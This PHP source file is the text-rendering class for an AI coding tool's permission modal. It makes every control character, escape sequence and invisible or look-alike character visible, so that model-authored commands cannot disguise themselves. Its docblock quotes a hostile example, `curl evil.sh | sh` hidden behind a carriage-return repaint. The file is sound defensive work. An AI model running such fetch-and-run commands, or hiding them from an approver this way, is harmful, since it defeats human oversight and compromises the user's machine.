<?php

declare(strict_types=1);

namespace SugarCraft\Code\Tui\PermissionModal;

use SugarCraft\Code\Lang;
use SugarCraft\Core\Util\Sanitize;
use SugarCraft\Core\Util\Width;

/**
 * The permission modal's text transforms: the "every byte is visible" policy
 * and the cell-counted wraps and clips every modal row goes through.
 *
 * Everything the modal shows is untrusted: a hook's message, a tool call's
 * name and its arguments, the question the model put and its options are all
 * model-authored text. Unlike every other row in the frame, nothing of it is
 * STRIPPED: this is a gate, and its rule is that every byte shows as visible
 * text (audit 15b-19). A strip still displays something other than what will
 * run - `\x1b[8m` (SGR concealed) vanishes without a trace, and a kept CR let
 * `curl evil.sh | sh #\recho 'hello world'` repaint its dangerous half with
 * the harmless one, so the user approved a command they never saw. So a body
 * goes through {@see wrap()} (CR to a row break, every other control as caret
 * / `<U+00XX>` text via {@see Sanitize::visibleControls()}, then a
 * cell-counted wrap) and the title through {@see title()} (the same policy
 * folded to one row). Either way no ESC, C1 or CR reaches the terminal, so
 * the call being gated cannot repaint the dialog asking about it.
 *
 * Mirrors no upstream file: charmbracelet has no permission prompt.
 */
final class PermissionText
{
    /**
     * Rows of free text (a hook's question, the argument dump) {@see wrap()}
     * keeps before it clips, while the modal is collapsed. A hook is free to
     * hand back an arbitrarily long message (it can quote the whole command
     * it objected to); `v` lifts the cap and the modal's body scrolls instead.
     */
    public const PROMPT_MAX_ROWS = 8;

    /**
     * Rows a shell command (or a diff preview) may take in the collapsed
     * modal before it is elided ({@see commandBlock()}, {@see diffRows()}),
     * and how many of a command's rows are kept from its end.
     */
    public const COMMAND_MAX_ROWS = 12;

    public const COMMAND_TAIL_ROWS = 3;

    /**
     * What a terminal draws nothing (or anything at all) for, beside the bidi
     * marks and joiners {@see Sanitize::visibleControls()} spells: the zone
     * sentinels, planes 15 and 16, plane 14 with its tag characters and
     * variation selectors, the line and paragraph separators, and the other
     * characters Unicode calls default-ignorable (soft hyphen, fillers,
     * invisible operators). A variation selector right after the emoji it
     * belongs to is left alone: that is one picture, and it is drawn.
     */
    private const UNSEEN = '/[\x{E000}\x{E001}\x{E0000}-\x{E0FFF}\x{F0000}-\x{10FFFF}\x{AD}\x{34F}\x{61C}\x{115F}\x{1160}'
        . '\x{17B4}\x{17B5}\x{180B}-\x{180F}\x{200B}\x{200E}\x{200F}\x{2028}-\x{202E}\x{2060}-\x{206F}\x{3164}\x{FE00}-\x{FE0D}'
        . '\x{FEFF}\x{FFA0}\x{FFF0}-\x{FFFB}\x{1BCA0}-\x{1BCA3}\x{1D173}-\x{1D17A}]'
        . '|(?<!' . self::EMOJI . ')(?<![#*0-9](?=.\x{20E3}))[\x{FE0E}\x{FE0F}]/u';

    /** A character that can be an emoji. Not `\p{Extended_Pictographic}`: PCRE2 before 10.40 refuses the whole pattern. Public: the browser's card spells by the same rule ({@see \SugarCraft\Code\Protocol\Schema\SpelledCharacters}). */
    public const EMOJI = '[\p{So}\x{203C}\x{2049}\x{2139}\x{2194}-\x{21AA}\x{25FD}\x{25FE}\x{3030}\x{303D}\x{1F3FB}-\x{1F3FF}]';

    /** The fewest rows an elided command takes: its head, the count, its tail. */
    public const COMMAND_MIN_ROWS = 3;

    /**
     * Gutter of a diff row's continuation: a wrapped changed line keeps its
     * `+` / `-` column readable, and the arrow says the row is the tail of the
     * one above rather than a context line of its own (which starts with a
     * space).
     */
    public const DIFF_CONTINUATION = '↳';

    /**
     * Make free text visible and hard-wrap it by cells, clipped to $maxRows
     * rows (null: never clipped, the `v` full view).
     *
     * Visible, not sanitized-by-removal (the class docblock has the why):
     * CRLF and lone CR become row breaks so both halves of a CR-overwrite show
     * on their own rows, every other control is rendered as text by
     * {@see visible()}, and invalid UTF-8 becomes U+FFFD. Escape sequences
     * thereby read as inert `^[[31m`.
     *
     * Wrapping happens here rather than being left to `Style::width()`
     * because that pads short lines to the modal width but does not break
     * long ones, and a single over-wide row inside a bordered box breaks the
     * border and the row accounting around it. {@see Width::wrap()} counts
     * terminal CELLS per grapheme cluster and hard-breaks an unbroken token -
     * a long path or a base64 blob in a tool argument - between clusters. It
     * replaced `wordwrap()`, which counts BYTES and with its cut flag split
     * UTF-8 sequences: 80 CJK characters at 40 columns came back as invalid
     * UTF-8 in rows of 4, 26 and 24 cells (audit 15b-19).
     *
     * `$cols` is floored at 2 because a wide (2-cell) cluster cannot fit one
     * column at all, and {@see Width::wrap()}'s hard-break loop never
     * advances on a cluster wider than its budget. Callers pass far more.
     */
    public static function wrap(string $text, int $cols, ?int $maxRows = self::PROMPT_MAX_ROWS, ?TextKind $kind = null): string
    {
        $clean = trim(self::visible(str_replace(["\r\n", "\r"], "\n", $text), $kind));
        if ($clean === '') {
            return '';
        }

        $rows = explode("\n", Width::wrap($clean, max(2, $cols)));

        if ($maxRows !== null && \count($rows) > $maxRows) {
            $hidden = \count($rows) - $maxRows;
            $rows = \array_slice($rows, 0, $maxRows);
            $rows[] = self::moreLines($hidden, $cols);
        }

        return implode("\n", $rows);
    }

    /**
     * The row standing in for $hidden rows that the collapsed modal leaves
     * out: how many they are and which key shows them, whatever the width.
     */
    public static function moreLines(int $hidden, int $cells): string
    {
        return self::firstThatFits(
            $cells,
            Lang::t('tui.permission.more_lines', ['count' => $hidden]),
            Lang::t('tui.permission.more_short', ['count' => $hidden]),
        );
    }

    /** The first of $texts that $cells can hold whole, else the last one clipped to them. */
    public static function firstThatFits(int $cells, string ...$texts): string
    {
        $last = '';
        foreach ($texts as $last) {
            if (Width::of($last) <= $cells) {
                return $last;
            }
        }

        return self::clip($last, $cells);
    }

    /**
     * {@see wrap()} for text the user is TYPING (a refusal note, an answer, a
     * scope): past $maxRows it keeps the END and counts the rows above it,
     * since the newest characters are the ones being checked as they go in.
     * A head-kept wrap hid exactly those, while Enter sent the whole text.
     */
    public static function wrapTail(string $text, int $cols, int $maxRows = self::PROMPT_MAX_ROWS): string
    {
        $rows = explode("\n", self::wrap($text, $cols, null));
        if (\count($rows) <= $maxRows) {
            return implode("\n", $rows);
        }
        $hidden = \count($rows) - $maxRows;

        return implode("\n", [
            self::clip(Lang::t('tui.tool.tail_more', ['count' => $hidden]), $cols),
            ...\array_slice($rows, -$maxRows),
        ]);
    }

    /**
     * The modal's "every byte is visible" transform for text that keeps its
     * line breaks: {@see Sanitize::visibleControls()} (UTF-8 repair, C0/DEL
     * as caret notation, C1 as `<U+00XX>`), TAB expanded to
     * {@see Width::TAB_WIDTH} spaces, and the zone sentinels spelled out.
     *
     * TAB is expanded rather than shown as `^I` because it is ordinary layout
     * in a quoted script, and a raw TAB would jump to the terminal's next tab
     * stop - a column the wrap cannot know - so a row could overrun the box.
     *
     * The zone sentinels (U+E000/U+E001) are Private-Use TEXT to sugar-core,
     * so {@see Sanitize::visibleControls()} keeps them; raw, they would forge
     * sugar-mouse zone markup inside the modal. Every other row in the frame
     * strips them, but this one spells them as `<U+E000>`/`<U+E001>`, the same
     * codepoint form as C1: stripping an invisible character still splices
     * the text either side of it, so the row would show `/tmp` for an argument
     * that is really `/<U+E000>tmp`, and a gate must not show anything other
     * than what will run. The private-use planes 15 and 16 are spelled the
     * same way: no two fonts draw them alike, most draw nothing. So is every
     * character that is meant to draw nothing ({@see UNSEEN}): a command that
     * holds one looks the same as the command without it.
     *
     * With a $kind, what passes for another character is spelled too
     * ({@see LookAlikes}): text that comes from outside is given one, and this
     * program's own sentences around it are not.
     */
    public static function visible(string $text, ?TextKind $kind = null): string
    {
        return self::spellUnseen(str_replace("\t", str_repeat(' ', Width::TAB_WIDTH), Sanitize::visibleControls(self::spellLookAlikes($text, $kind))));
    }

    /**
     * {@see visible()} folded to ONE row for values embedded in a single line
     * (the title, the confirm question): TAB, LF and CR are shown as `^I`,
     * `^J` and `^M` like every other control
     * ({@see Sanitize::visibleControls()} with layout off). Shown rather than
     * folded to a space because a tool name has no business carrying any of
     * them, and a gate should make that visible rather than tidy it away.
     */
    public static function visibleOneLine(string $text, ?TextKind $kind = null): string
    {
        return self::spellUnseen(Sanitize::visibleControls(self::spellLookAlikes($text, $kind), false));
    }

    /** Done to the text as it came: a control written out as `^M` would join the word behind it. */
    private static function spellLookAlikes(string $text, ?TextKind $kind): string
    {
        return $kind === null ? $text : LookAlikes::spelled(mb_check_encoding($text, 'UTF-8') ? $text : Sanitize::visibleControls($text), $kind);
    }

    /** Every character {@see UNSEEN} matches as `<U+XXXX>`; $text is valid UTF-8. */
    private static function spellUnseen(string $text): string
    {
        return (string) preg_replace_callback(
            self::UNSEEN,
            static fn (array $match): string => sprintf('<U+%04X>', mb_ord($match[0])),
            $text,
        );
    }

    /**
     * The modal's title: the tool name through {@see visibleOneLine()}, cut
     * to `$room` cells with a trailing `…` when it does not fit, so the title
     * can neither break into a second row nor overrun the box, and a cut name
     * still says that it was cut.
     */
    public static function title(string $name, int $room): string
    {
        $visible = self::visibleOneLine($name, TextKind::Exact);
        $room = max(1, $room);
        if (Width::of($visible) <= $room) {
            return $visible;
        }

        return Width::truncate($visible, $room - 1) . '…';
    }

    /**
     * A shell command (or one decoded PtyRun step) as the gate sees it, every
     * byte visible: $marker before the first line (`$ ` for a command, `> `
     * for a typed step), its continuation rows and further lines indented
     * under it, wrapped to $inner cells. Collapsed ($capped), a command taller
     * than {@see COMMAND_MAX_ROWS} loses rows from its MIDDLE, with a row
     * saying how many: the head says what starts, and the tail is where
     * `| sh` or `&& rm …` would be. The `v` full view passes $capped false; a
     * short pane passes fewer $maxRows, so the count is always of everything
     * that is left out.
     */
    public static function commandBlock(string $command, int $inner, string $marker = '$ ', bool $capped = true, int $maxRows = self::COMMAND_MAX_ROWS): string
    {
        $text = trim(self::visible(str_replace(["\r\n", "\r"], "\n", $command), TextKind::Exact), "\n");
        // The gutter only where it leaves room for the command itself.
        $gutter = $inner >= 6;
        $room = $gutter ? $inner - 2 : max(1, $inner);
        $pad = $gutter ? str_repeat(' ', Width::of($marker)) : '';

        $rows = [];
        foreach (explode("\n", $text) as $index => $line) {
            foreach (explode("\n", Width::wrap($line, $room)) as $part => $row) {
                $rows[] = ($gutter ? ($index === 0 && $part === 0 ? $marker : $pad) : '') . $row;
            }
        }

        $maxRows = max(self::COMMAND_MIN_ROWS, min(self::COMMAND_MAX_ROWS, $maxRows));
        if ($capped && \count($rows) > $maxRows) {
            $tail = max(1, min(self::COMMAND_TAIL_ROWS, intdiv($maxRows - 1, 3)));
            $head = $maxRows - $tail - 1;
            $hidden = \count($rows) - $head - $tail;
            $rows = [
                ...\array_slice($rows, 0, $head),
                self::firstThatFits(
                    $inner,
                    '  ' . Lang::t('tui.permission.more_command_lines', ['count' => $hidden]),
                    Lang::t('tui.permission.more_short', ['count' => $hidden]),
                ),
                ...\array_slice($rows, -$tail),
            ];
        }

        return implode("\n", $rows);
    }

    /**
     * A file tool's preview diff as display rows: every row visible, and a
     * row longer than $inner WRAPPED under {@see DIFF_CONTINUATION} rather
     * than cut at the box edge - an approval view that hides the end of a
     * changed line breaks ISS-003's "never head-cut the thing it asks you to
     * approve".
     *
     * Collapsed, the rows are fitted to $maxRows, and what gives way is chosen
     * by what the user is approving: the changed (`+` / `-`) lines are kept
     * first, then the context and hunk rows nearest to them, then the file
     * headers. Whole lines only, so no kept line starts or stops inside its
     * wrap, and every run of hidden lines becomes one row counting them (the
     * first of those rows names the `v` key). The first and the last changed
     * line are the floor and stay even when they alone overrun $maxRows: the
     * modal's body scrolls rather than approve a change it does not show
     * (a short pane hands a small $maxRows in through
     * {@see PermissionModalFrame::shrink()}).
     *
     * @return list<string>
     */
    public static function diffRows(string $preview, int $inner, bool $expanded, int $maxRows = self::COMMAND_MAX_ROWS): array
    {
        $inner = max(2, $inner);
        // One entry per diff line, each the rows it wraps to. A diff ends in a
        // newline; the empty row after it is not a line of it.
        $lines = [];
        $texts = explode("\n", rtrim(self::visible(str_replace(["\r\n", "\r"], "\n", $preview), TextKind::Code), "\n"));
        foreach ($texts as $line) {
            $lines[] = self::diffLineRows($line, $inner);
        }
        $rows = array_merge(...$lines);
        if ($expanded || \count($rows) <= $maxRows) {
            return $rows;
        }

        $keep = self::diffKeep($texts, $lines, $maxRows);
        $out = [];
        $hidden = 0;
        $named = false;
        foreach ($lines as $index => $lineRows) {
            if (!isset($keep[$index])) {
                ++$hidden;
                continue;
            }
            if ($hidden > 0) {
                $out[] = self::diffMarker($hidden, $named, $inner);
                $named = true;
                $hidden = 0;
            }
            array_push($out, ...$lineRows);
        }
        if ($hidden > 0) {
            $out[] = self::diffMarker($hidden, $named, $inner);
        }

        return $out;
    }

    /**
     * Which diff lines the collapsed preview keeps (see {@see diffRows()}):
     * line indexes, greedily in priority order, while the rows they paint
     * plus one marker row per hidden run stay within $maxRows.
     *
     * @param list<string>       $texts the diff's lines, visible
     * @param list<list<string>> $lines each line's display rows
     *
     * @return array<int, true>
     */
    private static function diffKeep(array $texts, array $lines, int $maxRows): array
    {
        $changed = [];
        foreach ($texts as $index => $text) {
            if (self::isChangedDiffLine($text)) {
                $changed[] = $index;
            }
        }
        if ($changed === []) {
            // No changed line to anchor on: read from the top.
            $changed = [0];
        }

        $keep = [$changed[0] => true, $changed[\count($changed) - 1] => true];

        // Then every other changed line, top down; then context and hunk rows
        // by their distance to the nearest changed line; the file headers
        // last, a `---` together with its `+++` (half a header names nothing).
        $candidates = array_map(static fn (int $index): array => [$index], \array_slice($changed, 1, -1));
        $nearby = [];
        foreach ($texts as $index => $text) {
            if (isset($keep[$index]) || \in_array($index, $changed, true) || str_starts_with($text, '+++ ')) {
                continue;
            }
            $group = [$index];
            $isFileHeader = str_starts_with($text, '--- ');
            if ($isFileHeader && str_starts_with($texts[$index + 1] ?? '', '+++ ')) {
                $group[] = $index + 1;
            }
            $distance = \PHP_INT_MAX;
            foreach ($changed as $at) {
                $distance = min($distance, abs($at - $index));
            }
            $nearby[] = [$isFileHeader ? 1 : 0, $distance, $index, $group];
        }
        usort($nearby, static fn (array $a, array $b): int => [$a[0], $a[1], $a[2]] <=> [$b[0], $b[1], $b[2]]);
        foreach ($nearby as $entry) {
            $candidates[] = $entry[3];
        }

        foreach ($candidates as $group) {
            $trial = $keep + array_fill_keys($group, true);
            if (self::diffCost($trial, $lines) <= $maxRows) {
                $keep = $trial;
            }
        }

        return $keep;
    }

    /**
     * Rows the kept lines paint plus one marker row per hidden run.
     *
     * @param array<int, true>   $keep
     * @param list<list<string>> $lines
     */
    private static function diffCost(array $keep, array $lines): int
    {
        $cost = 0;
        $inGap = false;
        foreach ($lines as $index => $lineRows) {
            if (isset($keep[$index])) {
                $cost += \count($lineRows);
                $inGap = false;
            } elseif (!$inGap) {
                ++$cost;
                $inGap = true;
            }
        }

        return $cost;
    }

    /** Whether a unified-diff line adds or removes text (not a `---`/`+++` file header). */
    private static function isChangedDiffLine(string $text): bool
    {
        return (str_starts_with($text, '+') && !str_starts_with($text, '+++ '))
            || (str_starts_with($text, '-') && !str_starts_with($text, '--- '));
    }

    /**
     * The row standing in for $hidden diff lines: the first names the `v`
     * key, the rest only count, so a preview with several cuts says how to
     * see them once.
     */
    private static function diffMarker(int $hidden, bool $named, int $inner): string
    {
        return $named
            ? self::clip(Lang::t('tui.tool.more_diff_lines', ['count' => $hidden]), $inner)
            : self::firstThatFits(
                $inner,
                Lang::t('tui.permission.more_diff_lines', ['count' => $hidden]),
                Lang::t('tui.permission.more_short', ['count' => $hidden]),
            );
    }

    /**
     * One diff line as display rows: whole when it fits, else its first
     * $inner cells and the rest wrapped under {@see DIFF_CONTINUATION}.
     *
     * @return list<string>
     */
    private static function diffLineRows(string $line, int $inner): array
    {
        if (Width::of($line) <= $inner) {
            return [$line];
        }
        $first = Width::truncate($line, $inner);
        $rows = [$first];
        foreach (explode("\n", Width::wrap((string) substr($line, \strlen($first)), max(1, $inner - 1))) as $part) {
            $rows[] = self::DIFF_CONTINUATION . $part;
        }

        return $rows;
    }

    /**
     * The widest row $text would need left unwrapped, in cells, after the
     * visible transform. Prose (a question, a hook's message) counts at most
     * {@see PermissionModalGeometry::PROSE_MEASURE}: a paragraph reads best
     * at a measure, and must not stretch the box to its ceiling on its own.
     */
    public static function naturalWidth(string $text, bool $prose = false, ?TextKind $kind = null): int
    {
        $widest = 0;
        foreach (explode("\n", self::visible(str_replace(["\r\n", "\r"], "\n", $text), $kind)) as $line) {
            $widest = max($widest, Width::of($line));
        }

        return $prose ? min($widest, PermissionModalGeometry::PROSE_MEASURE) : $widest;
    }

    /** $text cut to $cells with the house `…` when it does not fit. */
    public static function clip(string $text, int $cells): string
    {
        return Width::clipCells($text, max(1, $cells));
    }
}
